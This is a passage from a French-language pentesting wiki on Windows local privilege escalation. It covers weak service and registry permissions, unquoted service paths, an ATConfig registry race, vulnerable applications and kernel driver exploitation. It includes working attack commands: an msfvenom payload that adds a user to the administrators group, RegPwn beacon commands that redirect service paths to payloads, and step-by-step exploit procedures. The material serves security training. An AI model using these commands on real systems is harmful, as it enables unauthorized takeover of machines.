Si un service s’exécute en tant que **`LocalSystem`**, **`LocalService`**, **`NetworkService`** ou avec un compte de domaine privilégié, mais que **des utilisateurs disposant de faibles privilèges peuvent modifier le fichier EXE du service ou son dossier parent**, le service peut souvent être détourné en **remplaçant le binaire et en redémarrant le service**.

**Vérifiez si vous pouvez modifier le binaire exécuté par un service** ou si vous avez **les droits d’écriture sur le dossier** où se trouve le binaire ([**détournement de DLL**](dll-hijacking/index.html)).\
Vous pouvez obtenir tous les binaires exécutés par un service avec **wmic** (qui ne se trouve pas dans system32), puis vérifier vos autorisations avec **icacls** :

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Vous pouvez également utiliser **sc** et **icacls** :

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Recherchez les ACL dangereuses accordées à **`Everyone`**, **`BUILTIN\Users`** ou **`Authenticated Users`**, en particulier **`(F)`**, **`(M)`**, ou **`(W)`** sur l’exécutable du service ou sur le répertoire qui le contient. Une procédure d’exploitation pratique est la suivante :<sup>[[27]](#references)</sup>

1. Vérifiez le compte de service et le chemin de l’exécutable avec `sc qc <service_name>`.
2. Vérifiez que le binaire est modifiable avec `icacls <path>`.
3. Remplacez le binaire du service par une charge utile ou un binaire de service malveillant valide.
4. Redémarrez le service avec `sc stop <service_name> && sc start <service_name>` (ou attendez un redémarrage ou le déclenchement du service).

Vérifications automatisées utiles :<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Si un utilisateur standard ne peut pas redémarrer le service, vérifiez s’il démarre automatiquement au démarrage, si une action en cas d’échec le relance ou si l’application qui l’utilise peut le déclencher indirectement.

Un exécutable de service modifiable peut rester verrouillé par le processus qui l’exécute. Si un **service .NET Framework** possède un fichier `<service>.exe.config` adjacent modifiable, une configuration mal formée peut empêcher le CLR de démarrer lors du prochain redémarrage, libérant ainsi l’EXE avant l’exécution de `Main()`. Une fois le processus terminé, le binaire peut être remplacé ; son exécution dépend toujours d’un démarrage ultérieur du service. Il s’agit d’une alternative au [piratage de la configuration d’AppDomainManager](dll-hijacking/index.html), qui utilise le fichier de configuration modifiable sans remplacer l’EXE. Le remplacement du binaire nécessite également un accès en écriture à l’EXE, et un remplacement managé a besoin d’une configuration valide pour démarrer.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Autorisations de modification du registre des services

Vous devriez vérifier si vous pouvez modifier le registre d’un service.\
Vous pouvez **vérifier** vos **autorisations** sur le **registre** d’un service en exécutant :

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Le test d’autorisation d’origine était formulé ainsi :

Il convient de vérifier si **Authenticated Users** ou **NT AUTHORITY\INTERACTIVE** disposent d’autorisations `FullControl`. Si c’est le cas, le binaire exécuté par le service peut être modifié.

Vérifiez si **Authenticated Users** ou **NT AUTHORITY\INTERACTIVE** disposent de droits d’écriture dans le Registre sur une clé de service donnée. La présence d’une entrée ACL ne prouve pas à elle seule que l’accès est effectif : les entrées de refus, le jeton actuel et les autorisations héritées comptent aussi. Les droits sur une clé du Registre sont distincts des droits `SERVICE_CHANGE_CONFIG` et `SERVICE_START` sur l’objet service. Une élévation de privilèges nécessite également un champ de configuration du service exploitable, un moyen de déclencher le service et une identité de service plus privilégiée. Consultez la [référence des droits sur les clés du Registre](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) et la [référence des droits d’accès aux services](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) de Microsoft.

Pour modifier le chemin d’accès du binaire exécuté :

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Course critique sur un lien symbolique du Registre permettant d’écrire une valeur arbitraire dans HKLM (ATConfig)

Certaines fonctionnalités d’accessibilité de Windows créent des clés **ATConfig** propres à chaque utilisateur, qui sont ensuite copiées par un processus **SYSTEM** dans une clé de session HKLM. Une **course critique sur un lien symbolique** du Registre peut rediriger cette écriture privilégiée vers **n’importe quel chemin HKLM**, offrant ainsi un mécanisme d’**écriture de valeur** arbitraire dans HKLM.<sup>[[18]](#references)</sup>

Emplacements des clés (exemple : clavier visuel `osk`) :

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` répertorie les fonctionnalités d’accessibilité installées.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` stocke la configuration contrôlée par l’utilisateur.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` est créée lors de l’ouverture de session ou des transitions vers le bureau sécurisé, et l’utilisateur peut y écrire.

Déroulement de l’exploitation (CVE-2026-24291 / ATConfig) :

1. Renseignez la valeur **ATConfig de HKCU** que vous souhaitez faire écrire par SYSTEM.
2. Déclenchez la copie vers le bureau sécurisé (par exemple, **LockWorkstation**), ce qui lance le processus du courtier AT.
3. **Remportez la course** en plaçant un **oplock** sur `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml` ; lorsque l’oplock se déclenche, remplacez la clé **ATConfig de session HKLM** par un **lien du Registre** vers une cible HKLM protégée.
4. SYSTEM écrit la valeur choisie par l’attaquant dans le chemin HKLM redirigé.

Une fois l’écriture d’une valeur arbitraire dans HKLM obtenue, passez à l’élévation de privilèges locale en écrasant les valeurs de configuration du service :

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/ligne de commande)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Choisissez un service qu’un utilisateur standard peut démarrer (par exemple, **`msiserver`**) et déclenchez-le après l’écriture. **Remarque :** l’implémentation publique de l’exploit **verrouille la station de travail** dans le cadre de la course.

Outils d’exemple (RegPwn BOF / autonome) :<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Autorisations AppendData/AddSubdirectory sur le Registre des services

Si vous disposez de cette autorisation sur une clé de registre, cela signifie que **vous pouvez créer des sous-clés à partir de celle-ci**. Dans le cas des services Windows, cela **suffit pour exécuter du code arbitraire :**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Chemins de service sans guillemets

Si le chemin d’accès à un exécutable n’est pas entouré de guillemets, Windows tentera d’exécuter chaque chemin se terminant avant un espace.

Par exemple, pour le chemin `C:\Program Files\Some Folder\Service.exe`, Windows tentera d’exécuter :

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Listez tous les chemins de service sans guillemets, à l’exclusion de ceux des services Windows intégrés :

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Vous pouvez détecter et exploiter** cette vulnérabilité avec Metasploit : `exploit/windows/local/trusted\_service\_path` Vous pouvez créer manuellement un binaire de service avec Metasploit :

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Actions de récupération

Windows permet aux utilisateurs de spécifier les actions à effectuer en cas de défaillance d’un service. Cette fonctionnalité peut être configurée pour pointer vers un binaire. Si ce binaire peut être remplacé, une élévation de privilèges est peut-être possible. Vous trouverez plus de détails dans la [documentation officielle](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Cibles de scripts de tâches planifiées

Pour une tâche activée qui exécute `cmd.exe /c` avec un fichier `.bat` ou `.cmd`, vérifiez le script indiqué dans les **arguments de l’action** , ainsi que `cmd.exe`. La même règle s’applique à l’argument de fichier explicite d’un interpréteur, comme `-File` dans PowerShell. Si un fichier batch planifié contient un appel PowerShell `-File` littéral, examinez également les ACL du script référencé ; les variables, les conditions et l’enchaînement de commandes nécessitent un traçage manuel. Un script ou un répertoire parent modifiable par l’appelant ne constitue une piste d’exécution inter-comptes que si le principal configuré pour la tâche diffère de l’appelant et que la tâche exécute effectivement cette action. Une ACL autorisant uniquement l’ajout peut être importante pour les scripts, mais un `exit` antérieur ou un autre flux de contrôle peut rendre les lignes ajoutées inaccessibles. Vérifiez les ACL effectives, le [contexte d’exécution de la tâche](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), le répertoire de travail, le déclencheur et la stratégie de contrôle des applications avant de conclure à une élévation de privilèges. L’inventaire ne doit ni modifier le script ni démarrer la tâche.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Flux nommés sur les fichiers accessibles

Sur NTFS, un fichier lisible peut contenir un flux nommé `:$DATA` dont le contenu n’apparaît pas dans une liste de répertoires ordinaire. Pour un petit ensemble pertinent de sauvegardes ou de fichiers de configuration accessibles, examinez les **noms et tailles** des flux avant d’en ouvrir le contenu ; Windows les expose au moyen de [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), et PowerShell au moyen de [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Un nom de flux évoquant un secret n’est qu’une piste. Vérifiez les droits de lecture effectifs sur le fichier, la prise en charge des flux par le système de fichiers, la présence d’identifiants utilisables dans le flux et le compte auquel ils permettent réellement de s’authentifier. Évitez les analyses récursives des flux et l’affichage de leur contenu lors des énumérations de routine.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Entrées du programme d’assistance planifié du Windows Driver Kit

Le Windows Driver Kit facultatif comprend `StandaloneRunner.exe`, qui peut utiliser `command.txt`, `reboot.rsf` et un fichier de projet `working\rsf.rsf` situés dans son répertoire d’exécution. Une tâche planifiée ou un service qui lance cet utilitaire avec un compte privilégié peut transformer un accès en écriture de faible niveau de privilège à ces entrées en exécution de commandes dans le contexte de ce compte, même si l’exécutable de l’utilitaire lui-même est protégé. Confirmez l’identité du consommateur privilégié et que **les deux** fichiers annexes peuvent être créés ou modifiés ; trouver l’utilitaire ne suffit pas.

Pour une tâche planifiée, examinez le [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) de son action et les ACL des deux chemins des fichiers annexes. Si la tâche ne spécifie pas de répertoire de travail, le répertoire de l’exécutable n’est qu’une piste à vérifier, et non la preuve de l’emplacement où la tâche lit ses entrées. Le prérequis relatif au fichier de travail du projet doit également être satisfait. Vérifiez le principal réel de la tâche au lieu de supposer qu’elle s’exécute sous SYSTEM.

## Applications

### <span class="translation-source-anchor" id="installed-applications"></span>Applications installées

Vérifiez les **autorisations sur les fichiers binaires** (il est peut-être possible d’en écraser un pour élever ses privilèges) et sur les **dossiers** ([détournement de DLL](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Chemin de réparation de l’agent Windows Checkmk

[CVE-2024-0670](https://checkmk.com/werk/16361) concerne les anciennes versions de l’agent Windows Checkmk qui écrivaient des fichiers de commandes dans `C:\Windows\Temp`, puis exécutaient un fichier protégé en écriture déjà présent lorsque le remplacement échouait. Le fournisseur a corrigé le problème dans les versions 2.1.0p40, 2.2.0p23, 2.3.0b1 et 2.4.0b1. Vérifiez le niveau de correctif complet installé et si l’opération de l’agent concernée peut être exécutée ; une simple indication de branche telle que `2.1` ne permet pas d’établir l’exposition. L’énumération peut examiner la version, l’état du service et les autorisations sur Temp sans créer de fichiers ni déclencher de commandes de l’agent.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Examen du service SAML d’ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) concernait la version 6210 et les versions antérieures d’ADSelfService Plus ; le fournisseur a corrigé le problème dans la version 6211. Cette vulnérabilité n’est pertinente que si l’authentification unique SAML **est ou a été** activée. Une entrée de produit installé ou un chemin de service constitue donc une piste, et non un verdict de vulnérabilité : confirmez la version exacte, l’historique de la configuration SAML, l’accessibilité réseau du service et le compte sous lequel il s’exécute. L’exécution de code par l’intermédiaire du service hérite des privilèges de ce compte ; une exécution avec les privilèges SYSTEM nécessite une instance lancée sous SYSTEM. Un fichier `OfflineBackup_*.ezip` lisible dans le répertoire Backup du produit constitue une piste distincte liée à une sauvegarde chiffrée, et non la preuve qu’elle contient des identifiants utilisables ni que cette faille SAML est présente. Consignez son chemin et ses droits d’accès sans le décompresser lors d’une énumération de routine.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Limites entre le contrôleur Jenkins et les comptes de domaine

Sur un contrôleur Jenkins Windows, distinguez le droit de créer ou de configurer une tâche de celui de la lancer : [Jenkins documente ces droits séparément sous les noms `Job/Create`, `Job/Configure` et `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Un calendrier configuré ou un déclencheur distant peut fournir un autre moyen de lancer une compilation, mais vérifiez qu’il est activé et que la compilation s’exécute réellement. L’exécution s’effectue sous l’identité du contrôleur ou de l’agent sélectionné, et un identifiant stocké n’est utilisable que si le travail peut accéder à son périmètre. Par ailleurs, vérifiez l’accès aux métadonnées de `JENKINS_HOME` : Jenkins conserve les éléments d’identification et les clés de chiffrement dans `credentials.xml`, `secrets/hudson.util.Secret` et `secrets/master.key` ([stockage des secrets Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). Leur présence ne révèle pas à elle seule un mot de passe ; vérifiez **l’accès en lecture aux fichiers requis** et l’existence d’une voie distincte de réutilisation du compte, sans afficher de secrets dans des sorties partagées. Si ce compte dispose d’un droit d’écriture sur `scriptPath` de l’objet utilisateur AD, vérifiez qu’un chemin de script est modifiable et qu’un véritable processus de connexion ou consommateur planifié s’exécute sous l’identité de l’utilisateur cible avant de conclure à une exécution en tant qu’un autre utilisateur. Tout contrôle supplémentaire de groupes nécessite une vérification distincte des droits effectifs dans AD.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Identité de l’agent Azure Pipelines auto-hébergé

Dans un projet Azure DevOps Server ou Azure Pipelines, distinguez l’autorisation de **créer ou modifier** un pipeline de celle de le **mettre en file d’attente** et d’utiliser le pool d’agents sélectionné ; [Microsoft documente séparément les autorisations des pipelines](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) et [l’autorisation des pools](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops). Si un compte moins privilégié peut soumettre une étape de script et exécuter ce pipeline sur un agent Windows auto-hébergé, l’étape s’exécute sous [le compte du système d’exploitation configuré pour l’agent](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Vérifiez le pipeline exact, les restrictions de branche et de ressource, le pool autorisé, l’existence d’un travail exécutable et l’identité du service de l’agent avant d’affirmer qu’il y a passage à un autre utilisateur ou à SYSTEM. La simple présence d’un agent installé, d’un rôle de projet ou d’un droit d’écriture dans le dépôt n’est qu’une piste ; examinez les autorisations et les métadonnées locales du service sans lancer de compilation pendant l’énumération passive.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Identifiants de Microsoft Entra Connect Sync

[Microsoft distingue](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) le **compte de service ADSync**, qui exécute le service de synchronisation et accède à sa base de données SQL, du **compte de connecteur AD DS**, dont les autorisations d’annuaire dépendent des fonctionnalités de synchronisation configurées. Les identifiants du connecteur sont stockés sous forme chiffrée dans cette base de données, et les éléments de clé sont [protégés par DPAPI sous le compte de service ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). La présence d’un service de synchronisation installé, d’un groupe au nom évoquant des administrateurs locaux ou d’un accès à la base de données ne suffit pas à établir qu’un identifiant peut être déchiffré ni qu’une élévation de privilèges dans le domaine est possible. Examinez séparément les droits réels de lecture de la base de données, l’accès au compte de service et aux clés, l’installation et la configuration SQL, l’identité du connecteur configuré ainsi que les privilèges AD effectifs de cette identité. L’énumération courante ne doit révéler que les métadonnées du service et des accès, sans interroger ni afficher les secrets stockés.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Autorisations des DLL de prise en charge des pilotes d’imprimante

Un pilote d’imprimante installé peut conserver des DLL de prise en charge sous `C:\ProgramData` et les charger dans un processus d’impression plus privilégié. Examinez les ACL exactes du répertoire du pilote et des DLL, y compris celles des répertoires parents et des points d’analyse, même si l’énumération WMI des imprimantes est refusée. Pour le [problème CVE-2019-19363 du pilote d’imprimante Ricoh](https://www.ricoh.com/info/2020/0122_1), le chemin signalé était `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz` ; [la divulgation originale](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) décrit le chargement de DLL par `PrintIsolationHost.exe`. Une ACL autorisant l’écriture n’est qu’une piste : vérifiez les droits d’écriture effectifs après prise en compte des entrées de refus, que le pilote concerné est installé et charge le fichier avec une identité privilégiée, et si une mise à jour du pilote ou du programme de sécurité du fournisseur a corrigé l’installation. Ne déduisez pas une vulnérabilité du seul nom du répertoire ou de la version du pilote.

### <span class="translation-source-anchor" id="write-permissions"></span>Autorisations d’écriture

Vérifiez si vous pouvez modifier un fichier de configuration pour lire un fichier spécial, ou modifier un binaire qui sera exécuté par un compte administrateur (tâches planifiées).

Pour repérer les autorisations faibles sur les dossiers et fichiers du système, exécutez :

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Persistance/exécution par chargement automatique des plug-ins Notepad++

Notepad++ charge automatiquement toute DLL de plug-in située dans ses sous-dossiers `plugins`. Si une installation portable ou une copie modifiable est présente, déposer un plug-in malveillant permet d’exécuter automatiquement du code dans `notepad++.exe` à chaque lancement (y compris depuis `DllMain` et les rappels du plug-in).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Exécution au démarrage

**Vérifiez si vous pouvez écraser une entrée du Registre ou un binaire qui sera exécuté par un autre utilisateur.**\
**Lisez** la **page suivante** pour en savoir plus sur les **emplacements d’exécution automatique intéressants pour élever les privilèges** :


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Pilotes

Pour les primitives de corruption de mémoire dans les pilotes et leurs usages après la primitive, commencez par l’[index de recherche sur le noyau Windows](../../binary-exploitation/windows-kernel-exploitation/README.md). Les courses dans les opérations sur les fichiers et les bogues de vérification d’accès restent répertoriés ci-dessous.

Recherchez des pilotes **tiers suspects ou vulnérables**

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Si un pilote expose une primitive de lecture/écriture arbitraire dans le noyau (fréquente dans les gestionnaires IOCTL mal conçus), vous pouvez élever vos privilèges en dérobant directement un jeton SYSTEM dans la mémoire du noyau.<sup>[[13]](#references)</sup> Voir la technique détaillée étape par étape ici :

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Ressources connexes sur l’exploitation du noyau Windows :

Pour un cas de tampon circulaire en mode noyau avec des registres de lecture/écriture accessibles en écriture par l’utilisateur, voir la [variante USB MIDI à flux en boucle](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Pour les bogues de condition de concurrence où l’appel vulnérable ouvre un chemin Object Manager contrôlé par l’attaquant, ralentir délibérément la recherche (à l’aide de composants de longueur maximale ou de chaînes de répertoires profondes) peut prolonger la fenêtre de quelques microsecondes à plusieurs dizaines de microsecondes :

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>Use-after-free dans les files d’attente cancel-safe, divulgations du pool paginé et pivots vers les anneaux d’E/S

Certaines chaînes d’élévation de privilèges locales (LPE) du noyau Windows peuvent être constituées de deux bogues individuellement peu graves : une **condition de concurrence sur la durée de vie d’une file d’attente cancel-safe** qui libère une requête/CBD alors que le verrou de la file est encore détenu, et une divulgation par **libération du verrou avant la copie** qui révèle une allocation libérée du pool paginé lors de `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Notes d’audit et d’exploitation :

- **Libération sous verrou, puis annulation** : recherchez un chemin de réussite qui effectue **Acquire -> CompleteRequest/free -> Release** , tandis que le chemin d’annulation effectue **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Si le chemin de réussite atteint `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` avant de libérer le verrou CBDQ/CSQ, un thread bloqué dans `NtCancelIoFileEx -> IopCsqCancelRoutine` peut reprendre plus tard et transmettre un `PFLT_CALLBACK_DATA` libéré au rappel de suppression du pilote.
- **Récupérez l’objet de file libéré** avec une allocation du pool paginé de même taille, contrôlée par l’attaquant. Les entrées de file de données `NPFS` sont utiles, car leur contenu utile et leur taille sont contrôlables et peuvent ensuite être examinées à l’aide d’opérations de lecture/aperçu du canal nommé. Si l’objet libéré contient des liens de liste, remplacez-les par une **liste cyclique de faux nœuds de requête en mémoire utilisateur** afin que le pilote traite à plusieurs reprises des structures de requête définies par l’attaquant au lieu de s’arrêter à la tête de liste d’origine.
- **Transformez une écriture prévisible** : si la fausse requête redirige un pointeur de contexte imbriqué utilisé par les écritures de comptabilisation (horodatages / QPC / champs adjacents au compteur de références), vous pourriez obtenir une écriture dans le noyau dont **l’adresse est contrôlée, mais pas la valeur** . Dans ce cas, visez le champ **length/size** d’un objet de pool vaporisé plutôt qu’un pointeur final vers du code/des données, puis énumérez les objets vaporisés jusqu’à ce que l’objet corrompu provoque une **lecture hors limites dans le pool paginé**.
- **Schéma de divulgation exploitable par une condition de concurrence** : tout appel système qui fait `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` est un excellent candidat. La fiabilité s’améliore lorsque l’attaquant peut augmenter la taille du tampon copié (par exemple en ajoutant de nombreuses entrées de liste/ressources qui augmentent la taille finale d’allocation d’un sérialiseur), car une copie plus longue élargit la fenêtre de remplacement sans nécessairement faire planter la machine.
- **Cibles de remplissage riches en pointeurs** : les tableaux de tampons enregistrés des **I/O ring** Windows sont d’excellentes cibles de divulgation, car leur taille dans le pool paginé est contrôlée par l’attaquant (`8 * regBufferCnt`) et chaque élément est un pointeur du noyau vers un `_IOP_MC_BUFFER_ENTRY`. Fuitez l’un de ces tableaux, récupérez l’`IORING_OBJECT` environnant, puis corrompez **`RegBuffers`** et **`RegBuffersCount`** afin que les opérations I/O ring suivantes utilisent des entrées forgées par l’attaquant et permettent des lectures/écritures arbitraires dans le noyau. Si la seule écriture disponible vous donne un octet stable (par exemple à partir de `KUSER_SHARED_DATA+0x14`), utilisez des **écritures non alignées qui se chevauchent** pour construire un pointeur utilisateur composé d’octets répétés, tel que `0x0101010101010101`, mappez-le avec `VirtualAlloc`, et placez-y le tableau de tampons enregistrés forgé.<sup>[[30]](#references)</sup>

Indicateurs de débogage utiles :

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Une fois que la corruption de l’I/O ring vous donne des capacités de lecture/écriture arbitraires dans le noyau, dérobez un jeton SYSTEM en suivant la procédure habituelle après l’obtention de cette primitive :

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Primitives de corruption de mémoire des ruches du Registre

Les vulnérabilités modernes des ruches permettent de préparer des dispositions mémoire déterministes, d’exploiter des descendants HKLM/HKU accessibles en écriture et de transformer la corruption de métadonnées en débordements du pool paginé du noyau, sans pilote personnalisé. Découvrez ici la chaîne complète :

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Confusion de types en mode direct dans `RtlQueryRegistryValues` via des chemins contrôlés par l’attaquant

Certains pilotes acceptent un chemin de registre fourni par l’espace utilisateur, vérifient uniquement qu’il s’agit d’une chaîne UTF-16 valide, puis appellent `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` avec `RTL_QUERY_REGISTRY_DIRECT` vers une variable scalaire sur la pile, telle que `int readValue`. En l’absence de `RTL_QUERY_REGISTRY_TYPECHECK`, `EntryContext` est interprété selon le type de registre **réel** , et non selon celui auquel le développeur s’attendait.

Cela crée deux primitives utiles :<sup>[[24]](#references)[[25]](#references)</sup>

- **Mandataire confus / oracle** : un chemin absolu `\Registry\...` contrôlé par l’utilisateur permet au pilote d’interroger des clés choisies par l’attaquant, de révéler leur existence par les codes de retour ou les journaux et, parfois, de lire des valeurs auxquelles l’appelant ne pourrait pas accéder directement.
- **Corruption de mémoire du noyau** : une destination scalaire telle que `&readValue` est interprétée selon un type différent — `REG_QWORD`, `UNICODE_STRING` ou tampon binaire de taille définie — selon le type de valeur du registre.

Notes pratiques sur l’exploitation :

